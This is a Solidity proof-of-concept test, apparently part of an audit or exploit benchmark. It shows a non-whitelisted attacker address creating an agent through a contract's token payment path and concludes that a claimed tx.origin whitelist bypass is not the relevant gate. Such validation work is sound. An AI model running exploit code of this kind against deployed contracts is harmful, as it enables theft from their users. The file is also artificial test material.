// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9008_L11_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _protocol(address(blueprint));

        // Enable the payment path so createAgent is reachable without the whitelist wrapper.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        address attacker = address(0xA77AC4);
        _attacker(attacker);

        mockToken.mint(attacker, 1000e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), 1000e18);

        bytes32 pid = keccak256("attacker-direct-project");
        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithToken(
            pid,
            "base64Proposal",
            address(0),
            "https://server.example",
            address(mockToken)
        );

        // Baseline: a non-whitelisted EOA can create an agent directly via the token path,
        // so the claimed tx.origin whitelist bypass is not the relevant gate.
        assertTrue(requestID != bytes32(0), "non-whitelisted attacker could not create agent");
    }
}
